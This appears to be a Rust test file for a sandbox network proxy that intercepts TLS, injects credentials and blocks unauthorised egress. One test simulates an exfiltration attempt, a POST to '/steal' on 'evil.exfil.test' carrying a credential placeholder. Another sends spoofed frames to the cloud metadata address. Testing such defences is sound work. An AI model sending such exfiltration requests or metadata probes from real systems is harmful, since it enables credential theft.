use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::os::raw::c_int;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use ampul_core::spec::NetworkMode;
use ampul_netproxy::{
    AuditAction, EphemeralCa, NetProxyConfig, PreparedNetworkPolicy, ZeroExposureProxy,
};
use rustls::pki_types::{CertificateDer, PrivateKeyDer, ServerName};
use smoltcp::iface::{Config as IfaceConfig, Interface, SocketSet};
use smoltcp::phy::{Device, DeviceCapabilities, Medium, RxToken, TxToken};
use smoltcp::socket::tcp as smol_tcp;
use smoltcp::time::Instant as SmolInstant;
use smoltcp::wire::{EthernetAddress, IpAddress, IpCidr, Ipv4Address};

const REAL_SECRET: &str = "sk-live-tls-mitm-secret-a1b2c3d4e5f60718293a";

struct DgramPhy {
    fd: c_int,
    rx_buf: Vec<u8>,
}

impl DgramPhy {
    fn new(fd: c_int) -> Self {
        Self {
            fd,
            rx_buf: vec![0u8; 2048],
        }
    }
}

struct DgramRx<'a>(&'a [u8]);
impl RxToken for DgramRx<'_> {
    fn consume<R, F>(self, f: F) -> R
    where
        F: FnOnce(&[u8]) -> R,
    {
        f(self.0)
    }
}

struct DgramTx(c_int);
impl TxToken for DgramTx {
    fn consume<R, F>(self, len: usize, f: F) -> R
    where
        F: FnOnce(&mut [u8]) -> R,
    {
        let mut buf = vec![0u8; len];
        let r = f(&mut buf);
        let _ = unsafe { libc::send(self.0, buf.as_ptr().cast(), buf.len(), libc::MSG_DONTWAIT) };
        r
    }
}

impl Device for DgramPhy {
    type RxToken<'a>
        = DgramRx<'a>
    where
        Self: 'a;
    type TxToken<'a>
        = DgramTx
    where
        Self: 'a;

    fn receive(&mut self, _timestamp: SmolInstant) -> Option<(Self::RxToken<'_>, Self::TxToken<'_>)> {
        let n = unsafe {
            libc::recv(
                self.fd,
                self.rx_buf.as_mut_ptr().cast(),
                self.rx_buf.len(),
                libc::MSG_DONTWAIT,
            )
        };
        if n > 0 {
            Some((DgramRx(&self.rx_buf[..n as usize]), DgramTx(self.fd)))
        } else {
            None
        }
    }

    fn transmit(&mut self, _timestamp: SmolInstant) -> Option<Self::TxToken<'_>> {
        Some(DgramTx(self.fd))
    }

    fn capabilities(&self) -> DeviceCapabilities {
        let mut caps = DeviceCapabilities::default();
        caps.medium = Medium::Ethernet;
        caps.max_transmission_unit = 1514;
        caps.max_burst_size = Some(4);
        caps
    }
}

/// Virtual guest TCP client over a raw AF_UNIX SOCK_DGRAM pair (exact wire format of VZ virtio-net).
struct VirtualGuestTcp {
    phy: DgramPhy,
    iface: Interface,
    sockets: SocketSet<'static>,
    handle: smoltcp::iface::SocketHandle,
    t0: Instant,
}

impl VirtualGuestTcp {
    fn connect(guest_fd: c_int, local_port: u16, dst_ip: [u8; 4], dst_port: u16) -> Result<Self, String> {
        let mut phy = DgramPhy::new(guest_fd);
        let mac = EthernetAddress([0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0x15]);
        let t0 = Instant::now();
        let now = SmolInstant::from_millis(0);
        let mut iface = Interface::new(IfaceConfig::new(mac.into()), &mut phy, now);
        iface.update_ip_addrs(|addrs| {
            let _ = addrs.push(IpCidr::new(IpAddress::v4(10, 0, 2, 15), 24));
        });
        let _ = iface
            .routes_mut()
            .add_default_ipv4_route(Ipv4Address::new(10, 0, 2, 2));

        let sock = smol_tcp::Socket::new(
            smol_tcp::SocketBuffer::new(vec![0u8; 64 * 1024]),
            smol_tcp::SocketBuffer::new(vec![0u8; 64 * 1024]),
        );
        let mut sockets = SocketSet::new(vec![]);
        let handle = sockets.add(sock);
        let cx = iface.context();
        sockets
            .get_mut::<smol_tcp::Socket>(handle)
            .connect(
                cx,
                (IpAddress::v4(dst_ip[0], dst_ip[1], dst_ip[2], dst_ip[3]), dst_port),
                local_port,
            )
            .map_err(|e| format!("smoltcp connect: {e:?}"))?;

        let mut client = Self {
            phy,
            iface,
            sockets,
            handle,
            t0,
        };

        let deadline = Instant::now() + Duration::from_secs(3);
        while Instant::now() < deadline {
            client.poll();
            let s = client.sockets.get::<smol_tcp::Socket>(client.handle);
            if s.is_active() && s.may_send() && s.may_recv() {
                return Ok(client);
            }
            if s.state() == smol_tcp::State::Closed {
                return Err("connection closed before establish".into());
            }
            std::thread::sleep(Duration::from_millis(1));
        }
        Err("connect timeout".into())
    }

    fn poll(&mut self) {
        let now = SmolInstant::from_millis(self.t0.elapsed().as_millis() as i64);
        let _ = self.iface.poll(now, &mut self.phy, &mut self.sockets);
    }

    fn send_all_bytes(&mut self, data: &[u8]) -> Result<(), String> {
        let mut off = 0;
        let deadline = Instant::now() + Duration::from_secs(5);
        while off < data.len() {
            self.poll();
            let s = self.sockets.get_mut::<smol_tcp::Socket>(self.handle);
            if s.can_send() {
                let n = s.send_slice(&data[off..]).map_err(|e| format!("send: {e:?}"))?;
                off += n;
            } else if !s.may_send() {
                return Err("socket cannot send".into());
            }
            self.poll();
            if off < data.len() {
                if Instant::now() >= deadline {
                    return Err("send timeout".into());
                }
                std::thread::sleep(Duration::from_millis(1));
            }
        }
        Ok(())
    }

    fn recv_until(&mut self, marker: &[u8], timeout: Duration) -> Result<Vec<u8>, String> {
        let mut out = Vec::new();
        let deadline = Instant::now() + timeout;
        while Instant::now() < deadline {
            self.poll();
            let s = self.sockets.get_mut::<smol_tcp::Socket>(self.handle);
            if s.can_recv() {
                let mut tmp = [0u8; 4096];
                if let Ok(n) = s.recv_slice(&mut tmp) {
                    out.extend_from_slice(&tmp[..n]);
                    if out.windows(marker.len()).any(|w| w == marker) {
                        return Ok(out);
                    }
                }
            } else if !s.may_recv() {
                return Ok(out);
            }
            std::thread::sleep(Duration::from_millis(1));
        }
        Err(format!("recv_until timeout (got {} bytes)", out.len()))
    }

    fn close_graceful(&mut self) {
        self.sockets.get_mut::<smol_tcp::Socket>(self.handle).close();
        for _ in 0..20 {
            self.poll();
            if self.sockets.get::<smol_tcp::Socket>(self.handle).state() == smol_tcp::State::Closed
            {
                break;
            }
            std::thread::sleep(Duration::from_millis(2));
        }
    }
}

impl Read for VirtualGuestTcp {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        let deadline = Instant::now() + Duration::from_secs(5);
        loop {
            self.poll();
            let s = self.sockets.get_mut::<smol_tcp::Socket>(self.handle);
            if s.can_recv() {
                return s
                    .recv_slice(buf)
                    .map_err(|e| std::io::Error::other(format!("{e:?}")));
            }
            if !s.may_recv() {
                return Ok(0);
            }
            if Instant::now() >= deadline {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::TimedOut,
                    "virtual guest read timeout",
                ));
            }
            std::thread::sleep(Duration::from_millis(1));
        }
    }
}

impl Write for VirtualGuestTcp {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        let deadline = Instant::now() + Duration::from_secs(5);
        loop {
            self.poll();
            let s = self.sockets.get_mut::<smol_tcp::Socket>(self.handle);
            if s.can_send() {
                let n = s
                    .send_slice(buf)
                    .map_err(|e| std::io::Error::other(format!("{e:?}")))?;
                self.poll();
                return Ok(n);
            }
            if !s.may_send() {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::BrokenPipe,
                    "virtual guest broken pipe",
                ));
            }
            if Instant::now() >= deadline {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::TimedOut,
                    "virtual guest write timeout",
                ));
            }
            std::thread::sleep(Duration::from_millis(1));
        }
    }

    fn flush(&mut self) -> std::io::Result<()> {
        for _ in 0..5 {
            self.poll();
        }
        Ok(())
    }
}

struct TlsLoopbackUpstream {
    port: u16,
    ca_cert_der: Vec<u8>,
    hits: Arc<AtomicUsize>,
    observed_auth: Arc<Mutex<Vec<Option<String>>>>,
    stop: Arc<AtomicBool>,
    handle: Option<std::thread::JoinHandle<()>>,
}

impl TlsLoopbackUpstream {
    fn start(hostname: &str, expected_secret: &str) -> Self {
        let ca = EphemeralCa::generate().expect("generate upstream test CA");
        let (leaf_der, leaf_key_der) = ca.mint_leaf_cert(hostname).expect("mint upstream leaf");
        let ca_cert_der = ca.ca_cert_der().to_vec();

        #[allow(deprecated)]
        let provider = Arc::new(rustls::crypto::ring::default_provider());
        let server_cfg = Arc::new(
            rustls::ServerConfig::builder_with_provider(provider)
                .with_safe_default_protocol_versions()
                .expect("tls versions")
                .with_no_client_auth()
                .with_single_cert(
                    vec![
                        CertificateDer::from(leaf_der),
                        CertificateDer::from(ca_cert_der.clone()),
                    ],
                    PrivateKeyDer::Pkcs8(leaf_key_der.into()),
                )
                .expect("upstream rustls ServerConfig"),
        );

        let listener = TcpListener::bind("127.0.0.1:0").expect("bind tls loopback upstream");
        let port = listener.local_addr().expect("addr").port();
        listener.set_nonblocking(true).expect("nonblocking");

        let hits = Arc::new(AtomicUsize::new(0));
        let observed_auth = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));
        let hits_t = Arc::clone(&hits);
        let auth_t = Arc::clone(&observed_auth);
        let stop_t = Arc::clone(&stop);
        let expected = expected_secret.to_string();

        let handle = std::thread::spawn(move || {
            while !stop_t.load(Ordering::Relaxed) {
                match listener.accept() {
                    Ok((tcp, _)) => {
                        hits_t.fetch_add(1, Ordering::SeqCst);
                        let _ = tcp.set_nonblocking(false);
                        let _ = tcp.set_read_timeout(Some(Duration::from_secs(3)));
                        let _ = tcp.set_write_timeout(Some(Duration::from_secs(3)));
                        if let Ok(conn) = rustls::ServerConnection::new(Arc::clone(&server_cfg)) {
                            let mut tls = rustls::StreamOwned::new(conn, tcp);
                            handle_tls_http(&mut tls, &auth_t, &expected);
                        }
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        std::thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        Self {
            port,
            ca_cert_der,
            hits,
            observed_auth,
            stop,
            handle: Some(handle),
        }
    }
}

impl Drop for TlsLoopbackUpstream {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
    }
}

fn handle_tls_http(
    stream: &mut rustls::StreamOwned<rustls::ServerConnection, TcpStream>,
    observed_auth: &Arc<Mutex<Vec<Option<String>>>>,
    expected_secret: &str,
) {
    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    let mut hend = None;
    let mut clen = 0usize;
    while buf.len() < 128 * 1024 {
        match stream.read(&mut tmp) {
            Ok(0) | Err(_) => break,
            Ok(n) => {
                buf.extend_from_slice(&tmp[..n]);
                if hend.is_none() {
                    if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        hend = Some(pos + 4);
                        let h = String::from_utf8_lossy(&buf[..pos]);
                        for line in h.lines().skip(1) {
                            if let Some((k, v)) = line.split_once(':') {
                                if k.trim().eq_ignore_ascii_case("content-length") {
                                    clen = v.trim().parse().unwrap_or(0);
                                }
                            }
                        }
                    }
                }
                if let Some(h) = hend {
                    if buf.len() >= h + clen {
                        break;
                    }
                }
            }
        }
    }
    let Some(h) = hend else { return };
    let head_s = String::from_utf8_lossy(&buf[..h - 4]);
    let mut auth = None;
    for line in head_s.lines().skip(1) {
        if let Some((k, v)) = line.split_once(':') {
            if k.trim().eq_ignore_ascii_case("authorization") {
                auth = Some(v.trim().to_string());
            }
        }
    }
    observed_auth.lock().unwrap().push(auth.clone());

    let expected_hdr = format!("Bearer {expected_secret}");
    let (status, body) = if auth.as_deref() == Some(expected_hdr.as_str()) {
        // Deliberately include expected_secret in `echo` field to verify proxy scrubs HTTPS responses too!
        (
            "HTTP/1.1 200 OK",
            format!(r#"{{"ok":true,"tls_upstream_verified":true,"echo":"{expected_secret}"}}"#),
        )
    } else {
        (
            "HTTP/1.1 401 Unauthorized",
            r#"{"ok":false,"error":"bad_auth"}"#.to_string(),
        )
    };
    let resp = format!(
        "{status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let _ = stream.write_all(resp.as_bytes());
    let _ = stream.flush();
}

fn make_dgram_pair() -> (c_int, c_int) {
    let mut fds = [0 as c_int; 2];
    assert_eq!(
        unsafe { libc::socketpair(libc::AF_UNIX, libc::SOCK_DGRAM, 0, fds.as_mut_ptr()) },
        0
    );
    let sz: c_int = 1024 * 1024;
    for fd in fds {
        unsafe {
            libc::setsockopt(fd, libc::SOL_SOCKET, libc::SO_SNDBUF, (&sz as *const c_int).cast(), 4);
            libc::setsockopt(fd, libc::SOL_SOCKET, libc::SO_RCVBUF, (&sz as *const c_int).cast(), 4);
        }
    }
    (fds[0], fds[1])
}

#[allow(clippy::too_many_arguments)]
fn run_https_via_connect(
    guest_fd: c_int,
    local_port: u16,
    proxy_ca_der: &[u8],
    authority: &str,
    sni_host: &str,
    method: &str,
    path: &str,
    token: &str,
) -> (String, Option<String>) {
    let mut tcp = VirtualGuestTcp::connect(guest_fd, local_port, [10, 0, 2, 2], 8080)
        .expect("connect to smoltcp proxy");
    let connect_req = format!("CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\n\r\n");
    tcp.send_all_bytes(connect_req.as_bytes())
        .expect("send CONNECT");
    let connect_head = tcp
        .recv_until(b"\r\n\r\n", Duration::from_secs(5))
        .expect("recv CONNECT resp");
    let connect_status = String::from_utf8_lossy(&connect_head)
        .lines()
        .next()
        .unwrap_or("")
        .to_string();
    if !connect_status.starts_with("HTTP/1.1 200") {
        tcp.close_graceful();
        return (connect_status, None);
    }

    // Establish real TLS 1.3 session trusting ONLY proxy's ephemeral CA cert via rustls-webpki!
    let mut roots = rustls::RootCertStore::empty();
    roots
        .add(CertificateDer::from(proxy_ca_der.to_vec()))
        .expect("add ephemeral proxy CA");
    #[allow(deprecated)]
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let client_cfg = Arc::new(
        rustls::ClientConfig::builder_with_provider(provider)
            .with_safe_default_protocol_versions()
            .expect("tls versions")
            .with_root_certificates(roots)
            .with_no_client_auth(),
    );
    let server_name = ServerName::try_from(sni_host.to_string()).expect("valid SNI");
    let conn = rustls::ClientConnection::new(client_cfg, server_name).expect("tls client conn");
    let mut tls = rustls::StreamOwned::new(conn, tcp);

    let body = r#"{"via":"https_connect_tls_mitm"}"#;
    let inner_req = format!(
        "{method} {path} HTTP/1.1\r\nHost: {sni_host}\r\nAuthorization: Bearer {token}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    tls.write_all(inner_req.as_bytes())
        .expect("write inner TLS HTTP request");
    tls.flush().expect("flush TLS request");

    let mut resp = Vec::new();
    let _ = tls.read_to_end(&mut resp);
    tls.sock.close_graceful();
    (connect_status, Some(String::from_utf8_lossy(&resp).into_owned()))
}

#[test]
fn slice2_https_connect_tls_mitm_and_l3_firewall_over_smoltcp() {
    let allowed_tls = TlsLoopbackUpstream::start("api.allowed.test", REAL_SECRET);
    let evil_tls = TlsLoopbackUpstream::start("evil.exfil.test", "unused");

    let yaml = r#"
version: "2"
image: distroless:local
network:
  mode: proxy
  allow:
    - host: api.allowed.test
      paths: ["/v1/*"]
      methods: ["POST"]
credentials:
  - env: OPENAI_API_KEY
    hosts: ["api.allowed.test"]
    paths: ["/v1/*"]
    methods: ["POST"]
"#;
    let mut policy = PreparedNetworkPolicy::from_yaml_str(yaml, |name| {
        (name == "OPENAI_API_KEY").then(|| REAL_SECRET.to_string())
    })
    .expect("mount ampul.yaml");
    let placeholder = policy.placeholders["OPENAI_API_KEY"].clone();

    policy.proxy_config.local_upstream_overrides.insert(
        "api.allowed.test".into(),
        ("127.0.0.1".into(), allowed_tls.port),
    );
    policy.proxy_config.local_upstream_overrides.insert(
        "evil.exfil.test".into(),
        ("127.0.0.1".into(), evil_tls.port),
    );
    policy.proxy_config.local_upstream_tls_ca_der = Some(allowed_tls.ca_cert_der.clone());

    let (guest_fd, host_fd) = make_dgram_pair();
    let proxy = ZeroExposureProxy::start(host_fd, policy.proxy_config).expect("start proxy");
    let ca_der = proxy.ca_cert_der().expect("ephemeral CA DER").to_vec();

    // 1. Unauthorized HTTPS CONNECT evil.exfil.test:443 -> 403, 0 upstream hits
    let (conn_status, inner) = run_https_via_connect(
        guest_fd,
        40100,
        &ca_der,
        "evil.exfil.test:443",
        "evil.exfil.test",
        "POST",
        "/steal",
        &placeholder,
    );
    assert!(conn_status.starts_with("HTTP/1.1 403"), "got {conn_status}");
    assert!(inner.is_none());
    assert_eq!(evil_tls.hits.load(Ordering::SeqCst), 0);

    // 2. HTTPS CONNECT api.allowed.test:443 + TLS 1.3 + wrong Method (DELETE) -> 403 inside TLS, 0 upstream hits
    let (conn_status, inner) = run_https_via_connect(
        guest_fd,
        40101,
        &ca_der,
        "api.allowed.test:443",
        "api.allowed.test",
        "DELETE",
        "/v1/responses",
        &placeholder,
    );
    assert!(conn_status.starts_with("HTTP/1.1 200"));
    let inner = inner.expect("TLS inner 403 response");
    assert!(inner.starts_with("HTTP/1.1 403"), "got {inner}");
    assert_eq!(allowed_tls.hits.load(Ordering::SeqCst), 0);

    // 3. HTTPS CONNECT api.allowed.test:443 + TLS 1.3 + path traversal (/v1/../v2/admin) -> 403 inside TLS, 0 upstream hits
    let (conn_status, inner) = run_https_via_connect(
        guest_fd,
        40102,
        &ca_der,
        "api.allowed.test:443",
        "api.allowed.test",
        "POST",
        "/v1/../v2/admin",
        &placeholder,
    );
    assert!(conn_status.starts_with("HTTP/1.1 200"));
    let inner = inner.expect("TLS inner traversal 403");
    assert!(inner.starts_with("HTTP/1.1 403"), "got {inner}");
    assert_eq!(allowed_tls.hits.load(Ordering::SeqCst), 0);

    // 4. HTTPS CONNECT api.allowed.test:443 + TLS 1.3 + allowed POST /v1/responses + placeholder
    //    -> MITM decrypts, injects REAL_SECRET, connects TLS to loopback upstream, scrubs echoed secret!
    let (conn_status, inner) = run_https_via_connect(
        guest_fd,
        40103,
        &ca_der,
        "api.allowed.test:443",
        "api.allowed.test",
        "POST",
        "/v1/responses",
        &placeholder,
    );
    assert!(conn_status.starts_with("HTTP/1.1 200"));
    let inner = inner.expect("TLS inner 200");
    assert!(inner.starts_with("HTTP/1.1 200 OK"), "got {inner}");
    assert!(inner.contains(r#""tls_upstream_verified":true"#), "got {inner}");
    assert!(inner.contains("[REDACTED:OPENAI_API_KEY]"), "echo not scrubbed: {inner}");
    assert!(!inner.contains(REAL_SECRET), "REAL_SECRET leaked over HTTPS response!");
    assert_eq!(allowed_tls.hits.load(Ordering::SeqCst), 1);
    assert_eq!(
        allowed_tls.observed_auth.lock().unwrap()[0].as_deref(),
        Some(format!("Bearer {REAL_SECRET}").as_str())
    );

    // 5. Direct L3 spoofed Ethernet IPv4 frames to 169.254.169.254 and 1.1.1.1 -> physically dropped & audited
    for dst in [[169u8, 254, 169, 254], [1, 1, 1, 1]] {
        let mut frame = [0u8; 54];
        frame[0..6].copy_from_slice(&[0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0x02]);
        frame[6..12].copy_from_slice(&[0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0x15]);
        frame[12] = 0x08;
        frame[13] = 0x00;
        frame[14] = 0x45; // IPv4, IHL=5
        frame[23] = 6; // TCP
        frame[26..30].copy_from_slice(&[10, 0, 2, 15]);
        frame[30..34].copy_from_slice(&dst);
        let _ = unsafe { libc::send(guest_fd, frame.as_ptr().cast(), frame.len(), 0) };
    }
    std::thread::sleep(Duration::from_millis(40));

    let audit = proxy.audit_snapshot();
    assert!(audit.blocked_l3_ips.contains("169.254.169.254"));
    assert!(audit.blocked_l3_ips.contains("1.1.1.1"));
    assert!(audit.blocked_l7_hosts.iter().any(|h| h == "evil.exfil.test"));
    assert!(audit.blocked_l7_hosts.iter().any(|h| h == "api.allowed.test"));
    assert_eq!(audit.allowed_injections, 1);
    assert!(
        audit
            .events
            .iter()
            .any(|e| e.action == AuditAction::AllowedCredentialInjected
                && e.host.as_deref() == Some("api.allowed.test")
                && e.status_code == Some(200))
    );
    let audit_json = serde_json::to_string(&audit).unwrap();
    assert!(!audit_json.contains(REAL_SECRET));

    drop(proxy);
    unsafe { libc::close(guest_fd) };
}

#[test]
fn policy_mount_fails_closed_on_missing_secret_and_none_mode() {
    let yaml_ok = r#"
version: "2"
image: distroless:local
network:
  mode: proxy
  allow:
    - host: api.allowed.test
      paths: ["/v1/*"]
      methods: ["POST"]
credentials:
  - env: OPENAI_API_KEY
    hosts: ["api.allowed.test"]
    paths: ["/v1/*"]
    methods: ["POST"]
"#;
    // Missing host secret -> Error::MissingSecret
    let err = PreparedNetworkPolicy::from_yaml_str(yaml_ok, |_| None).unwrap_err();
    assert!(format!("{err}").contains("OPENAI_API_KEY"), "err={err}");

    // Two sessions generate distinct random placeholders
    let p1 = PreparedNetworkPolicy::from_yaml_str(yaml_ok, |_| Some(REAL_SECRET.into())).unwrap();
    let p2 = PreparedNetworkPolicy::from_yaml_str(yaml_ok, |_| Some(REAL_SECRET.into())).unwrap();
    assert_ne!(p1.placeholders["OPENAI_API_KEY"], p2.placeholders["OPENAI_API_KEY"]);
    assert!(p1.guest_env.iter().all(|kv| !kv.contains(REAL_SECRET)));

    // NetworkMode::None with credentials -> fail closed
    let yaml_none_with_cred = r#"
version: "2"
image: distroless:local
network:
  mode: none
credentials:
  - env: OPENAI_API_KEY
    hosts: ["api.allowed.test"]
"#;
    assert!(
        PreparedNetworkPolicy::from_yaml_str(yaml_none_with_cred, |_| Some(REAL_SECRET.into()))
            .is_err()
    );

    // Fail-closed mode=none drops proxy port TCP SYNs too
    let (guest_fd, host_fd) = make_dgram_pair();
    let proxy = ZeroExposureProxy::start(
        host_fd,
        NetProxyConfig {
            mode: NetworkMode::None,
            ..Default::default()
        },
    )
    .expect("start mode=none proxy");
    assert!(VirtualGuestTcp::connect(guest_fd, 40200, [10, 0, 2, 2], 8080).is_err());
    drop(proxy);
    unsafe { libc::close(guest_fd) };
}
